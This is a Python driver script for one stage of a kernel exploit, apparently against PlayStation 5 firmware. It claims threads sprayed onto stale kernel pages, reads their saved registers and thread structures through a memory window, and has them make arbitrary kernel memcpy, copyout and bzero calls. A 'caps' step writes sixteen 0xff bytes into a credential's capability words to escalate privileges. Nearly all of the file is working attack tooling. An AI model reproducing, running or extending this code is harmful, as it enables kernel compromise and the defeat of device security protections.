# -*- coding: utf-8 -*-
# run65.py — 2026-12-19 (after the clock reading 19:12:38): one kernel call a run on the page that is set up, each on the next
#   unused named page (one call costs one thread: the thread leaves by its chain after the call). The pages come from
#   work/fd18-state.json (step whoami); a thread is taken only when its id lies in the dense cluster of the ids (four ids far
#   below the others were seen on 2026-12-19 at 19:01 and are left alone). What was used is kept in work/run65-state.json.
#     pages                      the named pages with the words of their saved contexts
#     control                    the signal alone, to a named thread that is not on a stale page (it must come back)
#     td                         the lower 0xa40 bytes of the next free named page through the window (is the thread structure there?)
#     hop                        the mechanism alone on the next page
#     write                      the next page copies eight bytes of the page after it into that page's dead stack (memcpy)
#     call SRC LEN MODE [DST]    the next page makes this one call (copyout | bcopy | memcpy | bzero)
#     caps CAPS                  the next page copies sixteen ff bytes (staged on its own dead stack) to CAPS with memcpy
#     paper                      the page choice on a stand-in state; nothing else
import json, os, statistics, struct, subprocess, sys, time
W = '/tmp/v19/work/'
os.chdir(W)
USED = W + 'run65-state.json'


def say(s):
    print(s, flush=True)


def dense(tids):
    """the ids of one cluster: where the sorted ids have a gap wider than 200, the side with more ids is the cluster"""
    s = sorted(tids)
    if len(s) < 2:
        return set(s)
    gaps = [(s[i + 1] - s[i], i) for i in range(len(s) - 1)]
    g, i = max(gaps)
    if g <= 200:
        return set(s)
    low, high = s[:i + 1], s[i + 1:]
    return set(low if len(low) > len(high) else high)


def named(st):
    """the named pages that belong to one of our live sprayed threads, lowest page first"""
    rows = [(int(p), v) for p, v in sorted(st.get('named', {}).items(), key=lambda kv: int(kv[0]))]
    ours = {t.get('tid') for t in st.get('threads', {}).values() if t.get('tid')}
    # 2026-12-20: multi-batch sprays have thread-id gaps > 200 (e.g. 1019xx then 1023xx) but every
    # named page was matched by fd18 whoami to one of our own uvars; keep all of those.
    return [(p, v) for p, v in rows if v.get('tid') in ours]


def free(st):
    used = json.load(open(USED))['used'] if os.path.exists(USED) else []
    return [(p, v) for p, v in named(st) if p not in used]


def take(st):
    """the next unused page and its thread; marked used at once (a thread that ran once is gone)"""
    rows = free(st)
    assert rows, 'no unused named page is left'
    p, v = rows[0]
    used = json.load(open(USED))['used'] if os.path.exists(USED) else []
    used.append(p)
    json.dump(dict(used=used), open(USED, 'w'), indent=1)
    return p, v


def run(args):
    say('=== fd18.py %s  %s' % (' '.join(str(a) for a in args), time.strftime('%H:%M:%S')))
    p = subprocess.run([sys.executable, '-I', 'fd18.py'] + [str(a) for a in args], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    out = p.stdout.decode('utf8', 'replace')
    for l in out.split('\n'):
        if l.startswith('--- ') or l.startswith('gadgets:') or l.startswith('fd18.py ') or not l.strip():
            continue
        say(l[:240])
    return p.returncode, out


def state():
    return json.load(open(W + 'fd18-state.json'))


def paper():
    st = dict(named={'56': dict(tid=102272), '116': dict(tid=102283), '144': dict(tid=100983), '120': dict(tid=102267), '436': dict(tid=100987)})
    rows = named(st)
    assert [p for p, v in rows] == [56, 116, 120], rows
    json.dump(dict(used=[]), open(USED, 'w'))
    a, _ = take(st)
    b, _ = take(st)
    c, _ = take(st)
    assert (a, b, c) == (56, 116, 120) and free(st) == [], (a, b, c, free(st))
    json.dump(dict(used=[]), open(USED, 'w'))
    say('PAPER OK: pages %s; the far ids are left alone' % [p for p, v in rows])


def pcb_words(p):
    """the eight saved words at the top of stale page p, lowest (r15) first"""
    sys.path.insert(0, '/tmp/v19/work')
    sys.path.insert(0, '/tmp/v19/merge')
    import fdlib as L
    return struct.unpack('<8Q', L.peek(p, 0x3a40, 0x40))


def pcb(st):
    sys.path.insert(0, '/tmp/v19/work')
    sys.path.insert(0, '/tmp/v19/merge')
    import fdlib as L
    used = json.load(open(USED))['used'] if os.path.exists(USED) else []
    for p, v in named(st):
        d = L.peek(p, 0x3a40, 0x40)
        q = struct.unpack('<8Q', d)
        say('page %d: thread %d id %d %s; r15 %016x r14 %016x r13 %016x r12 %016x rbp %016x rsp %016x rbx %016x rip %016x' % (
            p, v['i'], v['tid'], 'USED' if p in used else 'free', q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7]))


def main():
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    if step == 'paper':
        paper()
        return
    st = state()
    assert not st.get('armed'), st.get('armed')
    if step == 'pages':
        pcb(st)
        return
    if step == 'control':
        """the control signal to a named thread that is NOT on a stale page: it must come back and leave"""
        on = {v['tid'] for v in st.get('named', {}).values()}
        cluster = dense([t['tid'] for t in st.get('threads', {}).values() if t.get('tid')])
        tid = next(t['tid'] for t in st['threads'].values() if t.get('tid') in cluster and t['tid'] not in on)
        rc, out = run(['signal', tid])
        ok = rc == 0 and 'IT CAME BACK' in out and 'the console is alive' in out
        say('control %s: %s' % ('PASSED' if ok else 'NOT PASSED', time.strftime('%H:%M:%S')))
        raise SystemExit(0 if ok else 1)
    if step == 'td':
        """the LOWER part of the next free named page through the window (no kernel call, no thread spent): if a thread is one
        16 KiB block — struct thread, then its stack, then the pcb — the lower bytes hold the thread structure, and its stack
        pointer field must be base + 0xa40 (0x3000 of stack up to the pcb at +0x3a40). A guide: proc at thread + 0x60, the
        stack at +0x68, the credential at +0x140 (13.60 code and the 14.00 research)."""
        p, v = free(st)[0]
        sys.path.insert(0, '/tmp/v19/work')
        sys.path.insert(0, '/tmp/v19/merge')
        import fdlib as L
        d = L.peek(p, 0, 0xa40)
        q = struct.unpack('<%dQ' % (len(d) // 8), d)
        base = v['base']
        say('page %d (kernel page %016x, thread %d id %d): the lower 0x%x bytes, words that are not zero' % (p, base, v['i'], v['tid'], len(d)))
        say('   words equal to base + 0xa40 (the stack, if the thread began at the page): %s; equal to base + 0x3a40 (the pcb): %s; the id %d: %s' % (
            ['+%#x' % (8 * i) for i, x in enumerate(q) if x == base + 0xa40], ['+%#x' % (8 * i) for i, x in enumerate(q) if x == base + 0x3a40],
            v['tid'], ['+%#x' % (8 * i) for i, x in enumerate(q) if x == v['tid'] or (x & 0xffffffff) == v['tid']]))
        for i in range(0, len(q), 4):
            if any(q[i:i + 4]):
                say('   +%04x  %s' % (8 * i, ' '.join('%016x' % x for x in q[i:i + 4])))
        json.dump(dict(page=p, base=base, tid=v['tid'], words=[x for x in q]), open(W + 'run65-td-%d.json' % p, 'w'))
        return
    p, v = take(st)
    q = pcb_words(p)
    say('--- page %d, thread %d id %d (kernel page %016x): rbx %016x r13 %016x r12 %016x rbp %016x rsp %016x rip %016x' % (
        p, v['i'], v['tid'], v['base'], q[6], q[2], q[3], q[4], q[5], q[7]))
    if step == 'hop':
        rc, out = run(['sgo', p, v['tid'], 0, 0, 'resume'])
        ok = rc == 0 and 'IT CAME BACK' in out and 'the console is alive' in out
    elif step == 'write':
        b, vb = free(st)[0]
        BB = vb['base']
        say('--- the destination page %d (kernel page %016x)' % (b, BB))
        rc, out = run(['sgo', p, v['tid'], BB + 0x3a78, 8, 'memcpy', BB + 0x2400])
        ok = rc == 0 and 'THE COPIED BYTES ARE THERE' in out and 'the console is alive' in out
    elif step == 'call':
        src, ln, mode = int(sys.argv[2], 0), int(sys.argv[3], 0), sys.argv[4]
        rest = [int(sys.argv[5], 0)] if len(sys.argv) > 5 else []
        rc, out = run(['sgo', p, v['tid'], src, ln, mode] + rest)
        ok = rc == 0 and 'IT CAME BACK' in out and 'the console is alive' in out
    elif step == 'caps':
        """sixteen bytes of ff into the credential's capability words: staged on the calling page's dead stack (+0x2600), then ONE
        memcpy call into CAPS (the address of the first capability word). elfldr sets ff × 16 — prior art on PS5."""
        caps = int(sys.argv[2], 0)
        assert caps >= 0xffff800000000000, 'a kernel address'
        sys.path.insert(0, '/tmp/v19/work')
        sys.path.insert(0, '/tmp/v19/merge')
        import fdlib as L
        L.poke(p, 0x2600, b'\xff' * 16)
        assert L.peek(p, 0x2600, 16) == b'\xff' * 16, 'the staged bytes are not in the page'
        say('--- sixteen ff staged at page %d +0x2600 (%016x)' % (p, v['base'] + 0x2600))
        rc, out = run(['sgo', p, v['tid'], v['base'] + 0x2600, 16, 'memcpy', caps])
        ok = rc == 0 and 'IT CAME BACK' in out and 'the console is alive' in out
    else:
        say('steps: pages | control | td | hop | write | call SRC LEN MODE [DST] | caps CAPS | paper')
        raise SystemExit(2)
    say('%s %s: %s' % (step, 'PASSED' if ok else 'NOT PASSED', time.strftime('%H:%M:%S')))
    raise SystemExit(0 if ok else 1)


if __name__ == '__main__':
    main()
